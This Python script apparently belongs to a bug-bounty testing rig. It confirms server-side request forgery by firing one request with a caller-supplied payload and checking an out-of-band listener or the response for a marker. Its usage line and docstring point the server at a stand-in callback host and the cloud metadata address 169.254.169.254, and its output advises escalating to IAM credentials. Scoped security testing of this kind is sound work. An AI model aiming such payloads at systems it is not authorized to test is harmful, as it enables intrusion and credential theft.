#!/usr/bin/env python3
"""prove-ssrf.py — the SSRF EXIT adapter for the hunter rig.

The rig's exit precondition: no finding until the primitive is REPRODUCED into an evidence bundle
with a canonical pass/verdict.json. For SSRF the mechanical pass is a SERVER-ATTRIBUTABLE callback:
the tested in-scope endpoint is made to issue a request that carries OUR unique marker, and that
marker then appears either (a) as an inbound hit in the OOB listener.log, or (b) reflected in the
response body (reflected SSRF / echoed internal response). Both are facts, not judgments.

The payload (the URL the server is coaxed into fetching — your OOB host, 169.254.169.254, an
internal host) is embedded by the caller in --url or --body. SCOPE governs the TESTED endpoint,
never the fetched URL; but the caller must only ever aim the server at their own OOB host or an
in-scope internal asset — this oracle fires ONE request and never pivots.

Stdlib only (urllib). Reuses scope-gate/scope.py as the ENTRY gate (RED -> exit 2). No response
body is returned to the model — it is capped and written to the bundle on disk only (no-exfil).

Usage:
  prove-ssrf.py --url "https://t/api/fetch?url=http://<marker>.oob.example/" --name <target> \
      --label ssrf-webhook --expect-marker '<marker>' [--method GET] [--body '...'] \
      [--header 'Skyscanner-Security: Bugcrowd'] [--listener-log rig/verify/listener.log] \
      [--scope f --oos f] [--insecure]
"""
import argparse, json, os, ssl, subprocess, sys, time
import urllib.request, urllib.error
from urllib.parse import urlparse
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
RIG = os.path.dirname(HERE)
WS = os.environ.get("RIG_REPO") or os.path.dirname(RIG)
SCOPE_GATE = os.path.join(RIG, "scope-gate", "scope.py")
MAXBODY = 4000
LOCAL_HOSTS = ("localhost", "127.0.0.1", "::1")


def is_local(url):
    h = (urlparse(url).hostname or "").lower()
    return h in LOCAL_HOSTS or h.endswith(".localhost")


def _status_class(st):
    if not st:
        return "other"
    c = st // 100
    return "%dxx" % c if 1 <= c <= 5 else "other"


def scope_gate(url, scope, oos):
    if not os.path.exists(SCOPE_GATE):
        print("[!] scope-gate not found; refusing to proceed on a live target.", file=sys.stderr)
        return False
    cmd = [sys.executable, SCOPE_GATE, url]
    if scope: cmd += ["--scope", scope]
    if oos: cmd += ["--oos", oos]
    r = subprocess.run(cmd, capture_output=True, text=True)
    sys.stderr.write(r.stdout + r.stderr)
    return r.returncode == 0


def parse_headers(pairs):
    out = {}
    for p in pairs or []:
        if ":" not in p:
            print(f"[!] bad --header {p!r} (need 'Name: Value')", file=sys.stderr); sys.exit(2)
        k, v = p.split(":", 1)
        out[k.strip()] = v.strip()
    return out


def send(url, method, headers, body, insecure):
    data = body.encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method.upper())
    for k, v in headers.items():
        if v is not None:
            req.add_header(k, v)
    ctx = ssl._create_unverified_context() if insecure else None
    try:
        with urllib.request.urlopen(req, timeout=25, context=ctx) as resp:
            return resp.status, resp.read(MAXBODY * 4).decode("utf-8", "replace"), None
    except urllib.error.HTTPError as e:
        return e.code, e.read(MAXBODY * 4).decode("utf-8", "replace"), None
    except Exception as e:
        return None, "", str(e)


def read_lines(path):
    if not os.path.isfile(path):
        return []
    with open(path, errors="replace") as f:
        return f.readlines()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True, help="the IN-SCOPE tested endpoint (SSRF payload embedded by caller)")
    ap.add_argument("--name", required=True, help="target name -> targets/<name>/evidence/")
    ap.add_argument("--label", required=True)
    ap.add_argument("--method", default="GET")
    ap.add_argument("--header", action="append", help="request header (repeatable; e.g. traffic-ID)")
    ap.add_argument("--body", default=None)
    ap.add_argument("--content-type", default="application/json")
    ap.add_argument("--expect-marker", required=True,
                    help="OUR unique marker: the OOB subdomain/token the server must call back, and/or "
                         "the string expected reflected from an internal/metadata response")
    ap.add_argument("--listener-log", help="OOB listener.log (default rig/verify/listener.log)")
    ap.add_argument("--scope"); ap.add_argument("--oos")
    ap.add_argument("--insecure", action="store_true", help="localhost/practice ONLY; ignored for public hosts")
    a = ap.parse_args()

    if not scope_gate(a.url, a.scope, a.oos):
        print("RED: scope gate did not confirm. Stop.", file=sys.stderr); sys.exit(2)

    log_path = a.listener_log or os.path.join(RIG, "verify", "listener.log")
    pre = read_lines(log_path)                       # pre-request lines -> only NEW hits count (attribution)

    allow_insecure = a.insecure and is_local(a.url)
    headers = parse_headers(a.header)
    if a.body is not None:
        headers.setdefault("Content-Type", a.content_type)
    status, body, err = send(a.url, a.method, headers, a.body, allow_insecure)

    time.sleep(1.0)                                  # give the server's out-bound call time to land
    post = read_lines(log_path)
    new = post[len(pre):] if len(post) >= len(pre) else post
    hit_line = next((ln.strip() for ln in new if a.expect_marker in ln), None)
    oob_hit = hit_line is not None
    reflected = a.expect_marker in (body or "")
    passed = bool(oob_hit or reflected)

    if oob_hit:
        verdict = "CONFIRMED SSRF (server-attributable OOB callback carried marker %r)" % a.expect_marker
    elif reflected:
        verdict = ("CONFIRMED SSRF (marker %r reflected in the response — the server fetched and "
                   "echoed the internal/OOB target)" % a.expect_marker)
    elif err:
        verdict = "NOT CONFIRMED (request error: %s; no OOB hit, no reflection)" % err[:120]
    else:
        verdict = ("NOT CONFIRMED (no OOB hit for marker %r and not reflected; try the Phase-4 bypass "
                   "ladder, confirm the listener is running, or widen the OOB window)" % a.expect_marker)

    ts = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%S")
    outdir = os.path.join(WS, "targets", a.name, "evidence", f"{a.label}-{ts}")
    os.makedirs(outdir, exist_ok=True)
    bundle = {"tool": "prove-ssrf.py", "url": a.url, "method": a.method, "label": a.label,
              "target": a.name, "expect_marker": a.expect_marker, "utc": ts,
              "verdict": verdict, "pass": passed,
              "oob_hit": oob_hit, "reflected": reflected, "status": status, "listener_log": log_path,
              "signal": {"oob_interaction": oob_hit, "status_class": _status_class(status)}}
    with open(os.path.join(outdir, "verdict.json"), "w") as f:
        json.dump(bundle, f, indent=2)
    if hit_line:
        with open(os.path.join(outdir, "listener-hit.txt"), "w") as f:
            f.write(hit_line + "\n")
    with open(os.path.join(outdir, "response.txt"), "w") as f:   # on-disk only, capped — never returned
        f.write((body or "")[:MAXBODY])
    with open(os.path.join(outdir, "summary.md"), "w") as f:
        f.write(f"# SSRF evidence — {a.label}\n\n**Verdict:** {verdict}\n\n"
                f"- tested endpoint: `{a.method} {a.url}`\n- marker: `{a.expect_marker}`\n"
                f"- OOB callback: **{oob_hit}**\n- reflected in response: **{reflected}**\n"
                f"- response status: {status}\n\n"
                f"Next: name the HIGHEST asset reached (redacted) — metadata/IAM creds or an internal "
                f"service is the P1/P2 escalation; prove reachability then STOP. Rate via VRT; chain the "
                f"escalation bundle into hunt_confirm_finding to raise severity.\n")

    print(f"\n{verdict}\n-> bundle: {outdir}")
    sys.exit(0 if passed else 1)


if __name__ == "__main__":
    main()
